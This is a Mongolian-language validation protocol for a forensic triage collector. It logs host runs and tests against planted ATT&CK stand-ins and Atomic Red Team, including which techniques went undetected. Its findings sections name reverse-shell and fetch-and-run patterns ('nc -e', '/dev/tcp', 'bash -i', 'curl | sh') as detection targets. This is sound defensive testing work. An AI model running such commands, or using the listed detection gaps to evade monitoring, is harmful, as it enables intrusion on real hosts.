# Бодит хост дээрх баталгаажуулалтын протокол

[English](VALIDATION.md) · [← README](../README.mn.md) · [Туршсан систем](TESTED.mn.md)

Автомат тестүүд CI runner болон нэг ажлын машин дээр ажилладаг. Энэ протокол бол
цуглуулагчийг **бодит, өөр өөр хост** дээр ажиллуулж, юу болсныг бичиж, зөрүү бүрийг
засвар эсвэл тодорхой хязгаар болгон хувиргадаг тусдаа алхам юм. Үр дүнг өөр хүн
давтаж чадвал л хэрэгтэй тул run бүр ижил зүйлсийг бүртгэнэ.

## Лабын нэг удаагийн шатны хамрах хүрээ

| Хост | Яагаад чухал вэ |
|---|---|
| Windows 10/11 ажлын машин (физик) | Бодит driver, бодит хэрэглэгчийн өгөгдөл, бодит AV |
| Өөр build-тэй Windows VM (жишээ нь Windows 10 22H2, эсвэл Server-ийн туршилтын image) | Өөр OS build, өөр анхдагч service |
| VirtualBox дахь Kali Linux | Debian гэр бүл, desktop service, VM орчин |
| RHEL гэр бүл, Ubuntu, openSUSE, Arch гэр бүлийн хост (хийгдсэн: [Туршсан систем](TESTED.mn.md)-ийг үз) | Өөр package manager, init, логийн бүтэц |

Цөөн хосттой шатыг ч бүртгэнэ; "Үр дүн" хүснэгт аль хостуудыг хамарсныг хэлдэг тул
ямар ч үр дүнг байгаагаас нь өргөн гэж уншихгүй.

## Run бүрийн өмнө

1. Шалгах эрхтэй хостоо ашигла. VM бол эхлээд snapshot ав.
2. Тэмдэглэ: OS ба build, физик эсвэл виртуал, хэл, хэрэглэгч ба эрхийн түвшин,
   аюулгүй байдлын програм, машин "чимээгүй" эсвэл өдөр тутмын хэрэглээнд байгаа эсэх.
3. Release-ийг татаж, ажиллуулахаасаа өмнө **шалга**:
   `SHA256SUMS.txt`, мөн `gh attestation verify <file> --repo ochmunkh/Tatar-Triage`.
4. Гаралтыг шалгаж болох хавтас руу бич; дискний сул зайг тэмдэглэ.

## Run-ууд

Хост бүрийг хоёр удаа ажиллуулна: нэг удаа эрхгүй, нэг удаа elevated (Administrator / `sudo`).

| Хувилбар | Команд |
|---|---|
| Windows | `powershell -NoProfile -ExecutionPolicy Bypass -File .\Tatar.ps1 -All -OutputPath <dir>` |
| Linux | `bash tatar-linux.sh --all --output <dir>` |

Мөн тэр хост дээр repository-ийн тестүүдийг ажиллуулж, хураангуй мөрүүдийг нь хадгал:

| Хувилбар | Команд |
|---|---|
| Windows | `tests\Invoke-Tests.ps1`, `tests\Test-Security.ps1 -Quick`, `tests\Test-Fuzz.ps1`, `tests\Test-Containment.ps1` (elevated) |
| Linux | `bash tests/run-tests.sh`, `bash tests/test-security.sh` (`strace` хэрэгтэй), `python3 tests/fuzz.py` |

## Run бүрд юу бүртгэх вэ

- Exit code, хугацаа, `summary.txt`-ийн `Errors` болон модулийн жагсаалт.
- `tatar.log`-ийн `WARN`, `ERROR` мөр бүр, тус бүр үнэн эсэх.
- Санах ойн оргил хэрэглээ болон хамгийн удаан модулиуд (`moduleStatus`).
- `manifest_sha256.txt`-ийг файлуудтай тулгаж шалгасан (`sha256sum -c` / `Get-FileHash`).
- Гаралтын хавтсаас гадуур юу нэг зүйл өөрчлөгдсөн эсэх (шинэ файл, ажилласаар
  үлдсэн шинэ процесс, шинэ firewall эсвэл registry бичлэг).

## Хост өөртэй нь тулгах шалгалт

Цуглуулагчийн хэлсэн зүйлийг тэр хост дээрх бие даасан эх сурвалжтай тулгана:

| Цуглуулагч хэлдэг | Юутай тулгах вэ |
|---|---|
| Сонсож буй port болон холболт | `ss -tulpen` / `netstat -ano` |
| Процесс болон командын мөр | `ps -eo pid,ppid,args` / `Get-Process` |
| Service болон замууд нь | `systemctl list-units` / `Get-Service`, `sc qc` |
| Account болон administrator | `getent passwd`, `net user`, `net localgroup administrators` |
| Scheduled task, run key, cron | үндсэн хэрэгслүүд |
| Finding | тус бүрийг унш: жинхэнэ сэжүүр, хүлээгдэж буй програм, эсвэл хуурамч дохио |

Finding бүрд аль нэгийг бич: **жинхэнэ сэжүүр**, **энэ хост дээр хүлээгдэж буй**,
**хуурамч дохио (алдаа)**, **байгааг нь мэдэж байгаа зүйлийг алдсан (цоорхой)**.
Хуурамч дохио эсвэл цоорхойг түүнийг үүсгэсэн нотолгооны мөрийн хамт issue болгон бүртгэнэ.

## Хүлээн авах шалгуур

Дараах бүгд биелвэл хост тэнцэнэ:

- Exit code 0 эсвэл 2, `FAILED` модульгүй, `summary.json` schema-д хүчинтэй.
- Аль ч модуль толгой хэсэгтээ заасан төсвөөс удаан биш; санах ойн оргил 500 MB-аас бага.
- Manifest баталгаажна; гаралтын хавтсаас гадуур юу ч өөрчлөгдөөгүй.
- Хуурамч дохио, цоорхой бүрийг зассан, эсвэл тэр хувилбарын хязгаарт бичсэн.
- Хостын ямар ч нууц (token, нууц үг, түлхүүр) гаралтын файлд гарахгүй.

## Үр дүн

Энэ хүснэгтийн дараах хэсгүүд нь огноотой шатууд. Тус бүр нэрлэсэн хувилбарынхаа хийснийг бүртгэж, хожмын хувилбарт зориулж дахин бичихгүй, байсан чигээр нь хадгалагдана; одоогийн тоо README-ийн *Баталгаажуулалт товчоор* хэсэг болон [Туршсан систем](TESTED.mn.md)-д байна.

Хост, run тус бүрд нэг мөр. Run бүрийн түүхий `summary.json`, `tatar.log`-ийг
хадгал; тэдгээр нь мөрийн нотолгоо.

| Огноо | Хост (OS, build, физик/VM) | Хувилбар | Эрх | Exit | Хугацаа | Finding (жинхэнэ / хүлээгдэж буй / хуурамч / цоорхой) | Тэмдэглэл |
|---|---|---|---|---|---|---|---|
| 2026-11-18 | Windows 11 Pro 10.0.26300, физик ажлын машин | Windows 1.8.0 | elevated биш | 0 | 58 с | 39 finding: баталсан жинхэнэ сэжүүр 0, хүлээгдэж буй 1 (`Admin`-д нууц үг шаардах туг байхгүй), `obfscan` / `indicators`-ийн ихэнх мөр хөгжүүлэгчийн машин дээр хүлээгдэж буй, 5 алдаа олдсон | AnyDesk-ийн UTF-16 лог уншигдаагүй; MOTW finding-д гарын үсэгтэй URL-ийн нэвтрэх мэдээлэл; Defender-ийн service-үүдийг хэрэглэгч бичих эрхтэй гэж мэдээлсэн; өөрийн тестүүд тэмдэглэгдсэн; ил powershell.exe тэмдэглэгдсэн. Бүгд 1.8.1-д засагдсан |
| 2026-11-18 | ижил хост | Windows 1.8.0 | elevated | 0 | 41 с | 41 finding; шалтгаан ижил; амжилтгүй нэвтрэлт нь түгжээтэй дэлгэц дээр local бичсэн (type 2, 127.0.0.1) | ACL уншигдах үед Defender-ийн хуурамч дохио давтагдсан |
| 2026-11-18 | Kali Rolling 6.19, VirtualBox VM | Linux 1.8.1 | root | 0 | 60 с | 0 finding, 0 WARN | Journal цуглуулаагүй (цоорхой); SUID walk 60 с-ээс 38 с; "Network artifacts saved" худал. 1.8.2-т засагдсан |
| 2026-11-18 | ижил хост | Linux 1.8.1 | root биш | 0 | 21 с | 0 finding, 1 ерөнхий WARN | `/etc/shadow`, `/etc/sudoers`, `btmp`-ийг хэлэлгүй алгассан. 1.8.2-т засагдсан |
| 2026-11-18 | Windows Sandbox (цэвэр Windows 11 Enterprise 10.0.26100, offline) x2 | Windows 1.8.1 | elevated (Sandbox-ийн account administrator; тэнд elevated бус run боломжгүй) | 0 | 20-25 с | Цэвэр систем дээр 2 finding: стандарт WMI SCM binding (алдаа, 1.8.2-т засагдсан), "local Administrators-ийн 1 гишүүн" (бодлого, хадгалсан) | Sandbox-д `container=True` гэж мэдээлнэ |
| 2026-11-18 | Windows Sandbox (цэвэр Windows 11 Enterprise 10.0.26100, offline) x2 | Windows 1.9.0 | elevated (Sandbox-ийн account administrator) | 0 | 17-23 с | Цэвэр систем дээр 1 finding: `WDAGUtilityAccount` бол Sandbox-ийн өөрийн administrator (тэнд хүлээгдэж буй). 1.8.1-ийн стандарт WMI binding finding алга болсон | 0 алдаа, 33 модуль бүгд `ok`; хоёр run ижил хурууны хээ өгнө (`tatar-diff`: шинэ 0, шийдэгдсэн 0, өөрчлөгдсөн 0); manifest баталгаажна (40/40 файл), хоёр JSON хүчинтэй. 29/30-р хэсэг 33-ын дараа хэвлэгдэнэ (гоо сайхны) |
| 2026-11-18 | Kali Rolling 6.19, VirtualBox VM | Linux 1.9.0 | root биш | 0 | 28 с | 0 finding | Journal-ийн хэсэглэл байгаа; `btmp`, `/etc/shadow`, `/etc/sudoers`-ийг `summary.json`-д хязгаар гэж нэрлэсэн; manifest баталгаажна; олдсон: run-ы өөрийн түр хавтас `timeline.csv`-д гарсан (засагдсан, гаргаагүй) |
| 2026-11-18 | ижил хост | Linux 1.9.0 | root | 0 | 27 с | 0 finding | Journal-ийн хэсэглэл байгаа, SUID/SGID жагсаасан, 78 binary hash хийсэн; SUID walk 27 с-ээс 18 с (хүйтэн диск) |
| 2026-11-18 | Windows 11 Pro 10.0.26300, физик хөгжүүлэгчийн ажлын машин | Windows 1.9.0 | elevated биш | 0 | 80 с | 34 finding: `obfscan` 18 (цуглуулагчийн өөрийн тест, installer-ийн хуулбар, гуравдагч талын script: хүлээгдэж буй), `useractivity` 8 (өөрийн build script: хүлээгдэж буй; дискэнд байхгүй болсон `xmrig` miner-ийн `.bat`-ийн хоёр MUICache бичлэг, Nexpose service script-ийн нэг: баталгаажуулахыг эзэнд нь үлдээсэн), `motw` 2, `rmm` 2 (өмнөх тестийн AnyDesk), hosts файл 1 (өөрийн anti-phishing бичлэг), `indicators` 1 (.NET single-file app-ийн Temp доорх 29,202 executable), `users` 2 (нууц үг шаардах тугүй account; Administrators-ийн гишүүн) | 0 алдаа, бүх модуль `ok`. Нэрлэсэн цоорхой: prefetch, shadow copy, бусад хэрэглэгчийн үйлдэл. Хамгийн удаан: `obfscan` 31 с, `indicators` 27 с (энэ run-ы дараа засагдсан, гаргаагүй) |
| 2026-12-13 | Artix Linux 2024 (OpenRC, systemd-гүй), kernel 6.10.6, VirtualBox VM | Linux 1.17.4 | root биш, `--quick` | 0 | 3 с | 0 finding | `indicators`-ийг цэвэр гэж биш, AccessDenied гэж мэдээлсэн |
| 2026-12-13 | ижил хост | Linux 1.17.4 | root, `--all` | 0 | 11 с | 1 finding, ихэвчлэн хэвийн (image-ийн `%wheel NOPASSWD`) | pacman package жагсаагдсан (1.17.3 дээр `apps` унасан); `logs` NotAvailable: image дээр auditd, syslog, байнгын journal байхгүй |
| 2026-12-13 | Manjaro 22, kernel 6.1.1, VirtualBox VM | Linux 1.17.4 | root биш, `--quick` | 0 | 3 с | 0 finding | `indicators` AccessDenied |
| 2026-12-13 | ижил хост | Linux 1.17.4 | root, `--all` | 0 | 13 с | 2 finding, хоёулаа ихэвчлэн хэвийн (`%wheel NOPASSWD`, VirtualBox-ийн SUID helper) | 18 модуль бүгд дууссан; pacman package жагсаагдсан |

## Техник суулгах шат (1.10.0)

Өмнөх бүх лабын шат цэвэр хост дээр ажиллаж, олох юм олоогүй. Энэ шат эсрэгээр нь хийдэг: түгээмэл техникүүдийн хоргүй stand-in суулгаж, цуглуулагч юу хэлснийг бүртгэнэ. Stand-in бол системийн binary-ийн хуулбар, registry утга эсвэл техникийн хэлбэртэй файл; аль нь ч malware биш, сүлжээнд хүрдэггүй.

| | Windows | Linux |
|---|---|---|
| Хост | Windows Sandbox, цэвэр Windows 11 Enterprise 10.0.26100, сүлжээ унтраалттай, administrator | нэг удаагийн container, root |
| Хувилбар | `Tatar.ps1 -All` 1.10.0 | `tatar-linux.sh --all` 1.10.0 |
| Суулгасан | 29 stand-in | 14 stand-in |
| Finding | 20 | 7 |
| Зөвхөн тайланд (нотолгоо цуглуулсан, finding-гүй) | 6 | 5 |
| Цуглуулаагүй эсвэл хамраагүй | 2 | 1 |
| Давтагдахгүй эсвэл ажиллуулаагүй | 1 | 1 |

Суулгах script-үүд repository-д ордоггүй. Тэд системийг санаатайгаар өөрчилдөг, нэг удаагийн машинаас гадуур ажиллахаас татгалздаг бөгөөд аюулгүй байдлын хэрэгслийн repository антивирусын engine-д dropper шиг харагдах зүйл агуулах ёсгүй.

### Windows

| ID | Техник | Stand-in | Үр дүн |
|---|---|---|---|
| W01 | T1547.001 | Хэрэглэгч бичих эрхтэй executable руу чиглэсэн HKCU Run key | Зөвхөн тайланд |
| W02 | T1547.001 | Хэрэглэгч бичих эрхтэй executable руу чиглэсэн HKLM Run key | Зөвхөн тайланд |
| W03 | T1547.001 | Startup хавтас дахь script | Зөвхөн тайланд |
| W04 | T1053.005 | Хэрэглэгч бичих эрхтэй executable руу чиглэсэн scheduled task | Зөвхөн тайланд |
| W05 | T1543.003 | Binary нь хэрэглэгч бичих эрхтэй хавтаст байгаа service | Finding (privesc, indicators) |
| W06 | T1574.009 | Хоосон зайтай, хашилтгүй замтай service | Finding (privesc) |
| W07 | T1569.002 | PsExec-ийнх шиг нэртэй service | Finding (privesc, indicators) |
| W08 | T1546.003 | WMI event subscription (filter, consumer, binding) | Finding (lateral) |
| W09 | T1136.001 | Administrators-д нэмсэн, нууц үг өгөөгүй шинэ local account | Finding (users: administrators). Хоосон нууц үг харагдахгүй: account үүсэхэд нууц үгийн огноо тавигддаг |
| W10 | T1136.001 | Нууц үг шаардахгүй тугтай шинэ local account | Finding (users, Review, 1.9.1-ийн дүрэм) |
| W11 | T1565.001 | hosts файлын override | Finding (network) |
| W12 | T1059.001 | -EncodedCommand-тай, нуугдмал, удаан ажилладаг powershell | Finding (process) |
| W13 | T1218 | mshta, regsvr32, certutil нэрлэсэн процессын командын мөр | Finding (process) |
| W14 | T1059 | Office нэртэй эцэг процесс powershell эхлүүлсэн | Finding (process, High) |
| W15 | T1219 | Хэрэглэгч бичих эрхтэй хавтас дахь, холболтын ул мөртэй зөөврийн remote-access client | Finding (rmm: High, мөн холболтын түүх) |
| W16 | T1036.007 | Temp хавтаст бичсэн давхар өргөтгөлтэй executable | Finding (indicators) |
| W17 | T1027 | FromBase64String болон IEX хэрэглэдэг script | Finding (obfscan) |
| W18 | T1204.002 | Mark-of-the-Web-тэй баримт | Зөвхөн тайланд (татсан баримт загвараараа ердийн зүйл) |
| W18b | T1204.002 | Mark-of-the-Web-тэй executable | Finding (motw) |
| W19 | T1548.002 | HKLM болон HKCU дахь AlwaysInstallElevated | Finding (privesc, High) |
| W20 | T1021.001 | Remote Desktop идэвхтэй (fDenyTSConnections = 0) | Цуглуулаагүй: тохиргоог уншдаггүй |
| W21 | T1135 | Хэрэглэгч бичих эрхтэй хавтас дээрх нэмэлт SMB share | Зөвхөн тайланд |
| W22 | T1070.001 | Security болон System лог цэвэрлэгдсэн | Finding (eventlogs, High, event 1102) |
| W23 | T1110 | 25 амжилтгүй нэвтрэлт | Давтагдахгүй: offline Sandbox 4625 event үүсгэж чадахгүй |
| W24 | T1059 | Run цонхонд бичсэн нуугдмал powershell | Finding (useractivity) |
| W25 | T1546.008 | sethc.exe дээрх Image File Execution Options debugger | Finding (persistence, High) |
| W26 | T1547.004 | Сунгасан Winlogon Userinit | Finding (persistence, High) |
| W27 | T1546.010 | AppInit_DLLs тавигдсан | Finding (persistence) |
| W28 | T1562.001 | Хэрэглэгч бичих эрхтэй замд зориулсан Defender exclusion | Цуглуулаагүй: Defender-ийн төлөв, exclusion-ыг уншдаггүй |

### Linux

| ID | Техник | Stand-in | Үр дүн |
|---|---|---|---|
| L01 | T1053.003 | /tmp-ээс binary ажиллуулдаг /etc/cron.d бичлэг | Зөвхөн тайланд (cron-ийн finding командад curl, wget, nc, base64 г.м. байхыг шаарддаг) |
| L02 | T1053.003 | Root crontab-ийн @reboot бичлэг | Ажиллуулаагүй: container-т crontab команд байхгүй |
| L03 | T1543.002 | /tmp-ээс binary ажиллуулдаг systemd unit | Зөвхөн тайланд (unit-уудыг жагсаадаг, дүгнэдэггүй) |
| L04 | T1098.004 | Root-д нэмэлт authorized SSH key | Finding (sshkeys; root-ийн ямар ч key-д гардаг тул үүнийг хүлээгдэж буйгаас ялгаж чадахгүй) |
| L05 | T1565.001 | /etc/hosts override | Finding (network) |
| L06 | T1136.001 | Хоёр дахь UID 0 account | Finding (users, High) |
| L07 | T1548.001 | Ердийн хавтаснаас гадуурх SUID хуулбар | Finding (suid) |
| L08 | T1036 | /tmp болон /dev/shm-д хаясан executable | Finding (indicators, тоо) |
| L09 | T1620 | Binary нь устсан ажиллаж буй процесс | Finding (process, High) |
| L10 | T1222.002 | /usr/local/bin дахь хүн бүр бичих эрхтэй script | Хамраагүй: шалгалт зөвхөн /etc, /bin, /sbin, /usr/bin, /usr/sbin-ийг гүйдэг |
| L11 | T1552.003 | Татаж ажиллуулах, setuid, netcat командтай Bash түүх | Finding (bashhistory) |
| L12 | T1059 | nc -e болон /dev/tcp нэрлэсэн процессын командын мөр | Зөвхөн тайланд (Linux-ийн процессын шалгалт командын мөр биш, устсан болон тогтворгүй замын binary-г дүгнэдэг) |
| L13 | T1110 | 30 амжилтгүй SSH нэвтрэлт (зохиомол auth.log мөр) | Зөвхөн тайланд (амжилтгүй мөрүүд тайланд байгаа; finding зөвхөн `lastb`-ийг тоолдог) |
| L14 | T1548.003 | NOPASSWD-тэй sudoers drop-in | Зөвхөн тайланд |

Linux хост container тул цуглуулагч ёсоороо `context` finding-ээ ч гаргасан.

### Үүнээс юу олдсон бэ

1-3-р зүйлийг дараа нь хэрэгжүүлсэн, гэхдээ 3-р зүйлийн амжилтгүй нэвтрэлтийн тоо зөвхөн `lastb`-ийг уншсан хэвээр байсан (доорх Linux-ийн хоёр дахь run-ыг үз); 4-р зүйл загвараараа.

1. **Хэрэглэгч бичих эрхтэй хавтас руу чиглэсэн autostart бичлэг** (Run key, Startup хавтас, scheduled task; Linux-д cron болон systemd unit) finding гаргадаггүй. 144 finding гаргаснаас 142 нь шуугиан байсан модулийн дараа Windows-ийн persistence модулийг санаатайгаар нарийн болгосон. Зөвхөн `C:\Users\Public`, `C:\ProgramData`, temp хавтас, Downloads доорх зорилтоор хязгаарласан, OneDrive, Teams, ихэнх updater байрладаг `AppData`-г оруулаагүй дүрэм л энгийн ажлын машин дээр чимээгүй байдаг.
2. **Windows Remote Desktop-ийн ч, Defender-ийн ч төлөвийг уншдаггүй.** Real-time protection унтраах, хэрэглэгч бичих эрхтэй замд exclusion тавих нь халдагчийн хамгийн түгээмэл эхний алхмуудын нэг. Exclusion-ыг уншихад Administrator хэрэгтэй; уншиж чадахгүй бол цуглуулагч үүнийгээ хэлэх ёстой.
3. **Linux-ийн процессын командын мөрийг дүгнэдэггүй** (`nc -e`, `/dev/tcp`, `bash -i`, `curl | sh`), харин Windows хувилбар дүгнэдэг. **Амжилтгүй нэвтрэлтийн finding зөвхөн `lastb`-ийн бичлэгийг тоолдог**; `auth.log` (эсвэл journal)-ийн амжилтгүй мөрүүд тайланд хуулагддаг ч тоологддоггүй. **sudoers `NOPASSWD`**-ийг цуглуулдаг ч тэмдэглэдэггүй. **Хүн бүр бичих эрхтэй эсэхийн шалгалт** `/usr/local`-ийг алгасдаг.
4. Загвараараа, хадгалсан: Mark-of-the-Web-тэй татсан баримт finding биш (executable бол finding), нэмэлт SMB share жагсаагддаг ч тэмдэглэгддэггүй, цуглуулагч хэзээ ч нэвтрэх оролдлого хийдэггүй тул хоосон нууц үг харагдахгүй.

### Энэ шатны хязгаар

Stand-in бол жинхэнэ халдлага биш; энд тэнцсэн илрүүлэлт жинхэнэ халдлагыг алдаж болно. Sandbox offline тул тэнд амжилтгүй нэвтрэлт үүсгэж чадаагүй. Эхний оролдлогуудын гурав нь цуглуулагчийн биш, суулгалтын алдаа байсан (хуулсан binary хуучин өөрчлөлтийн цагаа хадгалсан, хуулсан Store alias эхлээгүй, shell командын мөрийг оновчлоод алга болгосон) бөгөөд дээрх тооноос өмнө суулгалтад засагдсан.

### Хоёр дахь run, дээрх илрүүлэлтийн дараа (Linux)

Ижил 14 stand-in, шинэ цуглуулагчаар нэг удаагийн container-т root-оор дахин ажиллуулсан (есөн модуль; `lab/lab-linux.sh`, `lab/analyze.py`).

| ID | Өмнө | Дараа |
|---|---|---|
| L01 /tmp-ээс cron бичлэг | Зөвхөн тайланд | Finding (Review) |
| L03 /tmp-ээс systemd unit | Зөвхөн тайланд | Finding (Review) |
| L10 /usr/local/bin дахь хүн бүр бичих эрхтэй script | Хамраагүй | Finding (Review) |
| L12 reverse shell-ийн командын мөр | Зөвхөн тайланд | Finding (Review) |
| L14 sudoers NOPASSWD | Зөвхөн тайланд | Finding (Review) |
| L02 root crontab | Ажиллуулаагүй | Ажиллуулаагүй (container-т crontab команд байхгүй) |
| L04, L08, L11, L13 | Өөрчлөгдөөгүй | Өөрчлөгдөөгүй (L08-ийн finding файлуудын зөвхөн эхний 10-ыг нэрлэдэг тул stand-in finding-ийн текстэд биш, тайланд байна) |

Run хоёр зүйлийг харуулсан. `sleep 1800 # ... /dev/tcp/...` гэж бичсэн stand-in-д ийм командын мөр байдаггүй: shell тайлбарыг хаяж, `sleep`-ийг шууд эхлүүлдэг тул ямар ч цуглуулагч үүнийг харж чадахгүй; stand-in-ийг текстийг командын мөрөнд үлдээдэг `sleep 1800; : ...` болгож өөрчилсөн бөгөөд тэр нь олдсон. Мөн цуглуулагч шалгалтыг өөрөө ажиллуулж байсан shell-ийн командын мөрийг олсон нь текст командын мөрөнд байгаа үед хүлээгдэж буй зүйл. Цуглуулагчийн өөрийн процессын модыг алгасдаг тул өөрийн эх код дахь хэв маягууд хэзээ ч finding гаргахгүй.

`auth.log`-ийн амжилтгүй нэвтрэлтийг (L13) зөвхөн `lastb`-ээс тоолсон хэвээр байсан. Тэр цоорхойг дараагийн шатанд хаасан:

### Гурав дахь run, auth-log-ийн тооллын дараа (Linux)

Ижил 14 stand-in, console болон auth-log-ийн өөрчлөлттэйгээр нэг удаагийн container-т (Ubuntu 24.04) root-оор ажиллуулсан. Суулгаж болох 13 нь бүгд одоо finding эсвэл finding-д нэрлэгдсэн; L02-ийг суулгаж чадаагүй хэвээр (container-т `crontab` команд байхгүй).

| ID | Өмнө | Дараа |
|---|---|---|
| L13 нэг хаягаас 30 амжилтгүй SSH нэвтрэлт | Зөвхөн тайланд (`lastb`-д root болон `btmp` файл хэрэгтэй) | Finding (Review, T1110): "Repeated failed SSH logons from <address>: N in the last 200 auth-log lines", арав ба түүнээс дээш оролдлоготой аль ч хаягт гарна |

Тоолол модулийн аль хэдийн цуглуулдаг мөрүүдийг уншдаг тул нэмэлт эрх, нэмэлт хугацаа шаардахгүй. Арвын босго бол эхлэлийн цэг: хуучирсан нууц үгтэй service account ямар ч халдлагагүйгээр хүрч болно.

## Atomic Red Team шат (1.16.0-ийн дараа)

Өмнөх шатууд энэ хэрэгсэлд зориулж бичсэн stand-in суулгасан. Энэ шат өөр хүний бичсэн
тестүүдийг ажиллуулсан: ATT&CK-тай холбосон тестийн сан [Atomic Red Team](https://github.com/redcanaryco/atomic-red-team).
Тестүүдийг цуглуулагчийн мэдэгддэг техникүүдээр сонгож, дараа нь offline ажилладаг, татсан
binary шаардахгүйгээр шүүсэн: 25 техникийн 60 Windows тест, 12 техникийн 30 Linux тест. Run бүр
тестийн өмнө `-All` (эсвэл `--all`), дараа нь дахин; хоёр дахь run эхнийх нь гаргаагүй, тестийн
өөрийн гэр бүлийн техниктэй finding гаргавал тестийг олсон гэж тооцно. Windows нь Windows
Sandbox-д түүний administrator account-аар, Linux нь нэг удаагийн container-т root-оор
ажилласан.

### Windows (60 тест)

| Үр дүн | Тест | Аль нь |
|---|---|---|
| Finding | 8 | Security лог цэвэрлэгдсэн (T1685.005-1, -2, -4: event 1102-ийн нэг finding); `calc.exe` дээрх IFEO debugger (T1546.012-1); `notepad.exe` болон `whoami.exe` дээрх SilentProcessExit monitor (T1546.012-2, -3, энэ шатанд нэмсэн шалгалтын дараа); `Users\Public` дахь гарын үсэггүй, нэрийг нь өөрчилсөн payload (T1036-3); temp дахь decode хийсэн executable (T1140-1, temp-д бичсэн executable гэж гарсан) |
| Зөвхөн тайланд | 5 | Байхгүй файл болон Windows Security-ийн бичлэгийн нэрээр `calc.exe` руу чиглэсэн Run key (T1547.001-1, T1112-2), хоёр Startup хавтас дахь script (T1547.001-4), `cmd.exe` ажиллуулдаг scheduled task (T1053.005-1, -2). Бүгд тайланд жагсаагдсан; цуглуулагч зорилт нь хэрэглэгч бичих эрхтэй хавтаст байх үед л эдгээрийг дүгнэдэг |
| Алдсан, шалгалт дутуу | 15 | HKCU доорх Winlogon `Shell`, `Userinit`, `Notify` (T1547.004-1, -2, -3; зөвхөн HKLM-ийг уншдаг); `Lsa\OSConfig` security package (T1547.005-2; зөвхөн `Lsa`-г уншдаг); WDigest `UseLogonCredential` (T1112-3); fodhelper болон ComputerDefaults UAC bypass-д зориулсан HKCU доорх `ms-settings` handler (T1548.002-3, -4, -5); `RunOnceEx` (T1547.001-2); устгасан AMSI provider key (T1685-17); өөрчилсөн RDP port (T1021.001-2, -3); registry утгад хадгалсан encoded команд (T1027-3, T1059.001-10); `ProgramData` руу хуулсан `cmd.exe` (T1036-1) |
| Алдсан, олох юм үлдээгүй | 17 | Ажиллаад файл, key, процесс үлдээдэггүй команд (T1027-2, T1059.001-17, -18, T1059.003-2, -3, -6, T1218.005-2, -10, T1218.011-8, -9, T1105-22, T1021.002-2); Sandbox-д сүлжээ байхгүй үеийн DNS query-ийн хэв маяг (T1071.004-1, -2, -3); суулгаагүй Quick Assist (T1219-15); нуугдмал өргөтгөлийн харагдацын тохиргоо (T1112-1). Script-block logging болон 4688 дахь командын мөр эдгээрийн ихэнхийг хадгалах байсан; логийн цоорхойн тэмдэглэлүүд хоёулаа унтраалттай гэж хэлсэн |
| Тест Sandbox-д юу ч хийгээгүй | 15 | LSASS dump бичигдээгүй (T1003.001-2, -13); алсын хост, share эсвэл WMI зорилт хэрэгтэй (T1021.001-1, T1021.002-1, -4, T1047-4, -5, -6, T1053.005-3, T1105-11, -12); өөрчлөх service нь байхгүй (T1543.003-1, T1685-18); `bcdedit` татгалзсан (T1553.006-1); Defender ажиллахгүй байна (T1685-19) |

### Linux (30 тест)

| Үр дүн | Тест | Аль нь |
|---|---|---|
| Finding | 2 | `/tmp` дахь SUID binary (T1548.001-1, -3) |
| Зөвхөн тайланд | 6 | Зөвхөн `/tmp` руу бичдэг cron файл (T1053.003-2, -3), тэмдэглэгээний файлд хүрдэг systemd unit (T1543.002-1), sudoers дахь `timestamp_timeout=-1` болон `!tty_tickets` (T1548.003-3, -5), өөрчлөлтгүй дахин бичсэн `authorized_keys` (T1098.004-1, тестээс өмнө аль хэдийн finding) |
| Загвараараа алдсан | 10 | `.bashrc`, `.bash_profile`, `.shrc`-д нэмсэн хоргүй мөр (T1546.004-1, -2, -3; эхлэлийн файлыг хэв маягаар дүгнэдэг), `/tmp`-ээс ажиллаад алга болсон эсвэл зөвхөн тоологдсон shell script (T1059.004-1, -5, -6), base64 decode (T1140-5), `chmod` (T1222.002-1, -2, -3) |
| Тест ажиллаагүй | 4 | `crontab` команд байхгүй (T1053.003-1); хайх түүхийн файл байхгүй (T1552.003-1, -2, -3) |
| Алгассан | 8 | Бүх файлын системийг устгадаг (T1070.004-8), алсын хост хэрэгтэй (T1105-3, -4, -5), зөвхөн FreeBSD (T1140-6, T1543.002-2, T1548.001-2), editor нээдэг (T1548.003-1) |

### Үүнээс юу олдсон бэ

- **Гацсан туслах програм цуглуулалтыг зогсоосон (Windows, засагдсан).** T1546.012-3 нь `whoami.exe`
  дээр SilentProcessExit monitor тавьдаг. T1546.012-1 (`calc.exe`-ийн debugger болгосон `cmd.exe`)-тэй
  хамт `whoami` хэзээ ч гардаггүй: WER `cmd /c calc.exe`-ийг эхлүүлж, тэр нь `cmd.exe calc.exe`-ийг
  эхлүүлж, тэр нь оролт хүлээдэг. Тестийн дараах run `sysinfo` дээр бүрмөсөн зогссон. Одоо туслах
  програмууд хугацааны хязгаартай ажиллаж, устгагдахгүй, үлдээгддэг: ийм процессыг зогсоох нь
  дуудагчийг ижил monitor-ыг хүлээлгэдэг бөгөөд үүнийг лабын хоёр дахь run харуулсан, мөн устгах нь
  AV-07-г зөрчинө. Гурав дахь run `whoami.exe`-г нэрлэсэн хоёр тэмдэглэлтэйгээр 75 секундэд дууссан.
- **SilentProcessExit monitor-ыг уншдаггүй байсан (Windows, нэмсэн).** IFEO-ийн шалгалт зөвхөн
  `Debugger` утгыг уншдаг байсан; T1546.012-2, -3 алдагдсан. Одоо идэвхжүүлсэн үед High гарна.
- **Зөвхөн `/tmp` руу бичдэг cron job эсвэл unit тайланд гардаг байсан (Linux, засагдсан).** T1053.003-3,
  T1543.002-1 нь зөвхөн гаралтаа чиглүүлж эсвэл замыг аргумент болгон дамжуулж байхад `/tmp`-ээс
  програм эхлүүлсэн гэж мэдээлэгдсэн, бодит job-ууд үүнийг өдөр бүр хийдэг. Одоо зөвхөн temp хавтаст
  байгаа програм, эсвэл тэнд байгаа script-ийг shell, interpreter-т өгсөн үед л мэдээлнэ.
- **Map хийсэн гаралтын хавтас дээрх улаан Set-Acl алдаа (Windows, засагдсан).**

Дутуу байсан арван таван Windows шалгалтаас долоог нь Linux-ийн sudo credential caching-ийн хамт
1.17.0-д нэмсэн; бусдыг нь хуурамч дохионы зардалд нь хүрэхгүй гэж дүгнэсэн эсвэл хүрэх
боломжгүй (доорх дахин ажиллуулсан run-ыг үз).

### 1.17.0-аар дахин ажиллуулсан нь

Ижил 60 Windows тест, шинэ Sandbox-д, 1.17.0-ийн цуглуулагчаар:

| Үр дүн | Тест | Өөрчлөлт |
|---|---|---|
